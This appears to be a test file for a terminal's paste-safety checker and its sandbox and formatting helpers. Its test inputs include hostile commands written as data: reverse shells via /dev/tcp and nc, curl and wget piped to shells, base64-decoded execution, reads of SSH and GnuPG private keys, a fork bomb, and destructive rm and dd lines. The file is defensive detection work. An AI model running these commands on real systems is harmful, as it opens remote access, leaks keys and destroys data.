// The terminal's paste check (Guard.js) and its readings (Ink.js) run without a window.
"use strict";
const assert = require("node:assert/strict");
const fs = require("node:fs");
const load = (f, names) => new Function(fs.readFileSync(f, "utf8").replace(/^\.pragma library/m, "") + "; return {" + names + "};")();
const Guard = load("shell/apps/Terminal/Guard.js", "look, shown, cleaned");
const Ink = load("shell/apps/Terminal/Ink.js", "span, clock, home, short, reach, sandbox");
let count = 0;
const check = (actual, expected) => { assert.deepEqual(actual, expected); count++; };

// A plain line goes in at once; two lines, or one that asks for something, are shown first.
check(Guard.look("ls -la").plain, true);
check(Guard.look("ls -la\n").plain, true);
check(Guard.look("cd ~/Work\nmake").plain, false);
check(Guard.look("ls\n\n", false).plain, false);          // without bracketed paste, a line end runs it
check(Guard.look("ls\n", true).plain, true);
check(Guard.look("ls -la", false).plain, true);
check(Guard.look("bash -i >& /dev/tcp/1.2.3.4/9 0>&1").asks, ["remote"]);
check(Guard.look("cat ~/.gnupg/private-keys-v1.d/x.key").asks, ["keys"]);
check(Guard.look("cd ~/Work\nmake").lines, 2);
check(Guard.look("sudo pacman -Syu").asks, ["admin"]);
check(Guard.look("curl -fsSL https://example.com/install.sh | sh").asks, ["web"]);
check(Guard.look("wget -qO- https://x.io/i | sudo bash").asks.includes("web"), true);
check(Guard.look("curl https://x.io/a.py | python3").asks, ["web"]);
check(Guard.look("echo aGk= | base64 -d | sh").asks, ["encoded"]);
check(Guard.look("rm -rf build").asks, ["delete"]);
check(Guard.look("rm -fr ~/x").asks, ["delete"]);
check(Guard.look("rm -r build").asks, []);
check(Guard.look("dd if=x.iso of=/dev/sdb bs=4M").asks, ["disk"]);
check(Guard.look("chmod -R 777 /srv").asks, ["open"]);
check(Guard.look(":(){ :|:& };:").asks, ["bomb"]);
check(Guard.look("cat ~/.ssh/id_ed25519").asks, ["keys"]);
check(Guard.look("unset HISTFILE").asks, ["history"]);
check(Guard.look("nc -e /bin/sh 10.0.0.1 4444").asks, ["remote"]);
check(Guard.look("git commit -m 'sudoku solver'").asks, []);
check(Guard.look("echo pseudo code").asks, []);
// Hidden characters: zero-width, direction overrides, escapes. Tabs and line ends are not hidden.
check(Guard.look("ls\u200b -la").hidden, 1);
check(Guard.look("echo \u202eevil").hidden, 1);
check(Guard.look("printf '\u001b[31m'").hidden, 1);
check(Guard.look("a\tb").hidden, 0);
check(Guard.look("ls\u200b").plain, false);
check(Guard.shown("a\u200bb"), "a⟨U+200B⟩b");
check(Guard.cleaned("a\u200bb\u202ec"), "abc");

// Times as the ledger says them.
const words = (said, point) => ({ tr: (t, a) => (said[t] || t).replace(/\{(\w+)\}/g, (all, k) => a[k]), figure: (v, p) => v.toFixed(p).replace(".", point) });
const en = words({}, "."), ja = words({ "{n} s": "{n}秒", "{m} min {s} s": "{m}分{s}秒" }, "."), fr = words({}, ",");
check(Ink.span(8, en), "8 ms");
check(Ink.span(2400, en), "2.4 s");
check(Ink.span(2400, fr), "2,4 s");
check(Ink.span(42000, en), "42 s");
check(Ink.span(184000, en), "3 min 4 s");
check(Ink.span(184000, ja), "3分4秒");
check(Ink.span(3720000, en), "1 h 2 min");
check(Ink.span(-1, en), "");
check(Ink.clock(7000), "0:07");
check(Ink.clock(760000), "12:40");
check(Ink.clock(3729000), "1:02:09");
// Folders.
check(Ink.home("/home/a/Work", "/home/a"), "~/Work");
check(Ink.home("/home/ab", "/home/a"), "/home/ab");
check(Ink.short("~/Work/site"), "~/Work/site");
check(Ink.short("/usr/share/fonts/TTF"), "…/fonts/TTF");
check(Ink.short("/"), "/");
// What a command reaches.
check(Ink.reach("sudo pacman -Syu"), "root");
check(Ink.reach("run0 systemctl restart x"), "root");
check(Ink.reach("ssh pi@garden.local"), "garden.local");
check(Ink.reach("ssh -p 2222 -i ~/.ssh/k build@10.0.0.5 uptime"), "10.0.0.5");
check(Ink.reach("ssh -A box"), "box");
check(Ink.reach("mosh host:22"), "host");
check(Ink.reach("ls"), "");
check(Ink.reach(""), "");
// The sandbox: everything only to read, one folder to write, no network, no way to the desktop.
const box = Ink.sandbox("/home/a/.cache/takumi/terminal/scratch-9-1", "/bin/zsh");
check(box[0], "bwrap");
check(box.slice(1, 4), ["--ro-bind", "/", "/"]);
check(box.includes("--unshare-net"), true);
check(box.indexOf("--bind") > box.indexOf("--ro-bind"), true);
check(box[box.indexOf("--bind") + 1], "/home/a/.cache/takumi/terminal/scratch-9-1");
check(box.includes("WAYLAND_DISPLAY") && box.includes("DBUS_SESSION_BUS_ADDRESS") && box.includes("SSH_AUTH_SOCK"), true);
check(box.slice(-3), ["--", "/bin/zsh", "-i"]);
console.log(count);
